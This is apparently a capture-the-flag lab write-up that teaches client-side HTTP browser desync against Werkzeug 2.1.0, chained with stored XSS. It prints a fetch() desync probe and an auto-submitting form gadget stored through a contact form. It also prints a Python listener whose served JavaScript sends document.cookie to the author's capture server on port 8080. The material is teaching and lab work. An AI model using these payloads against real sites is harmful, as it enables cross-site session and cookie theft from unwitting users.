# HTTP Browser Desync

## Room overview

This room teaches client-side HTTP request desynchronisation and combines it with stored cross-site scripting (XSS). The practical flag challenge is Task 6; Tasks 1–5 explain the ideas used there. Task 7 is a separate help section for the Task 6 challenge.

The issue is a disagreement about HTTP request boundaries. A browser and server reuse a connection, but the vulnerable server does not consume the whole body of one request. Leftover bytes can be treated as another request. In the room’s final chain, stored contact content makes the victim browser send the crafted request.

## Attack chain

| Stage | What happens | Why it matters |
|---|---|---|
| Stored gadget | The contact feature stores the submitted content. | The victim later loads content supplied through the form. |
| Desync request | A form sends a POST with request-like text in its body. | The vulnerable server leaves part of the body unread. |
| Follow-up request | The browser sends another request on the reused connection. | The server may interpret leftover bytes as a new request. |
| Port 1337 response | The victim browser reaches the AttackBox listener. | That listener returns the room’s JavaScript response. |
| Port 8080 callback | The browser makes the follow-up request to the capture listener. | The flag appears in the logged request path. |

## Task 1 — Introduction

Traditional request smuggling often involves a disagreement between two server components, such as a proxy and a backend. Browser desynchronisation instead affects the connection between a browser and a web server.

The browser matters because it sends the initial request and later requests over its own connection. If the server and browser disagree about where a request ends, a later request can be processed using bytes left behind from an earlier one. The attacker needs a way to make the victim load content that sends the crafted request.

## Task 2 — HTTP features

### Pipelining

Pipelining allows a client to send multiple HTTP requests without waiting for a response to each earlier request.

**Answer:** Pipelining

### Keep-Alive

Keep-Alive allows multiple HTTP requests to reuse one TCP connection.

**Answer:** Keep-Alive

These terms describe different things. Pipelining is about sending requests before earlier responses arrive; Keep-Alive is about reusing the TCP connection. Reuse is important for browser desync because a later request can arrive on the same connection as an earlier request with unread body bytes.

## Task 3 — HTTP Browser Desync

In a Browser Desync attack, the browser’s connection to the web server is desynchronised.

**Which component is desynchronised?**  
Browser

**How many HTTP requests are sent during a Browser Desync attack?**  
Three

At a high level, the browser sends a crafted request, leftover bytes are interpreted as another request, and the browser sends a later request on the reused connection. The important part is that the browser and the server no longer agree about the request boundaries.

## Task 4 — HTTP Browser Desync Identification

### Example vulnerable application

The room uses a small Flask app to demonstrate the issue. It accepts GET and POST requests at the same route and listens on port 5000:

    from flask import Flask

    app = Flask(__name__)

    @app.route("/", methods=["GET", "POST"])
    def index():
        return """
        CVE-2022-29361
        Welcome to the Vulnerable Web Application
        """

    if __name__ == "__main__":
        app.run("0.0.0.0", 5000)

The room identifies the affected server as Werkzeug 2.1.0. The relevant behaviour is that the server can keep a connection alive without properly consuming unread request-body bytes before processing another request.

The example app on port 5000 belongs to this identification task. The practical challenge later uses challenge.thm on port 80.

### Browser-side test

The room’s test uses fetch() to send a POST whose body contains text formatted like another HTTP request:

    fetch('http://MACHINE_IP:5000/', {
      method: 'POST',
      body: 'GET /redirect HTTP/1.1\r\nFoo: x',
      mode: 'cors',
    })

What each part does:

- fetch() makes the request from the browser.
- The outer request uses POST.
- The body contains a second request line and header.
- mode: 'cors' sets the browser’s cross-origin request mode.

The room describes an unexpected 404 after the test and a page refresh as evidence that the request stream was interpreted unexpectedly. A CORS console warning alone does not prove the request never reached the server; the browser can be unable to read a response even if it sent a request.

This code belongs in Firefox Developer Tools → Console. When I first pasted JavaScript into Bash, Bash returned syntax errors because it is not a JavaScript runtime.

**Which JavaScript function can help perform a Browser Desync attack?**  
fetch

**Which security mechanism is bypassed via the Browser Desync attack?**  
CORS

The room’s answer is CORS. The desync changes how a later request and response are associated with a reused connection; it does not mean browsers stop applying their ordinary cross-origin rules.

## Task 5 — HTTP Browser Desync exploit chaining XSS

A desync condition alone does not make a victim send the crafted request. The room combines it with stored XSS: the application stores submitted content, and a victim later visits a page that renders the content unsafely.

The room contrasts two contact views:

- At /securecontact, submitted markup is displayed as text. The room’s example, <script>alert(1)</script>, appears literally and does not run.
- At /vulnerablecontact, stored content is interpreted. In the room’s example, the script runs and displays an alert.

The form gadget used in the chain is:

    <form id="btn" action="http://challenge.thm/" method="POST" enctype="text/plain">
      <textarea name="GET http://YOUR_IP:1337 HTTP/1.1
    AAA: A">placeholder1</textarea>
      <button type="submit">placeholder2</button>
    </form>
    <script>btn.submit()</script>

The form submits a POST to the vulnerable site. The text/plain encoding avoids normal form encoding so the request-like text is preserved. The textarea’s name contains the crafted request line and header, and the script submits the form automatically. The server leaves request-body bytes unread; the browser’s later request on the reused connection can then be interpreted using those bytes.

**Which technique can be combined with Browser Desync to steal a user session?**  
XSS

## Task 6 — Challenge

Task 6 is the room’s practical challenge. Its instructions break the work into four stages: identify the desync, find a feature that stores a gadget, build the payload, and combine everything.

### 6.1 Map the hostname

The AttackBox address was 10.82.102.178. The lab machine address was 10.82.164.0. I checked the AttackBox hosts file:

    cat /etc/hosts

The relevant line was:

    10.82.164.0 challenge.thm

This made the lab site available at http://challenge.thm. The victim uses the hostname. The embedded request in the form points to my AttackBox.

### 6.2 Submit the gadget through Contact

I opened http://challenge.thm/contact. It had Name and Message fields. I used ordinary text in Name and put the complete gadget in Message. While composing it, I briefly had <script> in Name; I removed it. The message field held the form gadget.

This is the content I submitted, with my AttackBox IP in the embedded request:

    <form id="btn" action="http://challenge.thm/" method="POST" enctype="text/plain">
      <textarea name="GET http://10.82.102.178:1337 HTTP/1.1
    AAA: A">placeholder1</textarea>
      <button type="submit">placeholder2</button>
    </form>
    <script>btn.submit()</script>

After submission, the saved-content page displayed the message. Opening a local HTML file only made my own browser load it; storing the message through the contact feature was needed for the victim flow.

### 6.3 Start the first listener on port 1337

I saved the following as server.py in the AttackBox:

    #!/usr/bin/python3

    from http.server import BaseHTTPRequestHandler, HTTPServer


    class ExploitHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path == "/":
                self.send_response(200)
                self.send_header("Access-Control-Allow-Origin", "*")
                self.send_header("Content-type", "text/html")
                self.end_headers()
                self.wfile.write(
                    b"fetch('http://10.82.102.178:8080/' + document.cookie)"
                )


    def run_server(port=1337):
        server_address = ("", port)
        httpd = HTTPServer(server_address, ExploitHandler)
        print(f"Server running on port {port}")
        httpd.serve_forever()


    if __name__ == "__main__":
        run_server()

I started it in one terminal:

    sudo python3 server.py

The terminal printed:

    Server running on port 1337

I mistyped python3 as pyhton3 once, which caused a command-not-found error. After correcting the spelling, the server started.

The port-1337 listener returns the room’s JavaScript response. That response targets port 8080. Browsing to port 1337 directly showed the JavaScript as text because my own browser was opening the response as a page; that direct visit was only a connectivity check.

### 6.4 Start the capture listener on port 8080

In a second terminal, I started Python’s basic HTTP server:

    sudo python3 -m http.server 8080

I kept both servers running. Port 1337 returned the JavaScript response; port 8080 logged the follow-up request path. A 404 from the basic server was expected because the path containing the flag was not a file.

### 6.5 Trigger the vulnerable view and inspect the logs

I opened http://challenge.thm/vulnerablecontact, the view that interprets the stored message. The victim browser then followed the desynchronised request chain.

At first, the logs showed requests from 10.82.102.178, my AttackBox. Those were my own checks. The later requests from 10.82.164.0 showed that the lab machine had reached the listeners.

The port-8080 log contained a request path like:

    /flag=THM%7BSMUGGLING_IS_FUN%7D

The server returned 404 because that path was not a file, but the request path was still printed in the log. The encoded braces decode as %7B → { and %7D → }.

The decoded flag was:

    THM{SMUGGLING_IS_FUN}

My first answer submission was marked incorrect. I rechecked the log, removed the /flag= prefix and the URL encoding, and entered the decoded flag. The room then showed Correct Answer and Room completed: 100%.

## Task 7 — Challenge Help

Task 7 is a separate help section for the Task 6 practical challenge. It restates the sequence:

1. Map challenge.thm to the lab machine in /etc/hosts.
2. Use the browser-side test to identify the desync behaviour.
3. Store the gadget through the contact feature.
4. Run the response listener on port 1337.
5. Run the capture server on port 8080.
6. Trigger the vulnerable contact view and read the flag from the port-8080 log.

The help page also demonstrates the difference between the safe and vulnerable contact views and why the victim’s visit to the vulnerable page matters.

## Task 8 — Conclusion

The room shows how connection reuse can become an attack surface when a server does not consume request bodies consistently. Keep-Alive permits connection reuse; a parsing flaw can then make the browser and server disagree about request boundaries.

The challenge combines that flaw with stored XSS. The contact form stores the gadget, the vulnerable view runs it in the victim’s browser, port 1337 serves the next response, and port 8080 records the flag request.

**Author:** Gresa Hisa
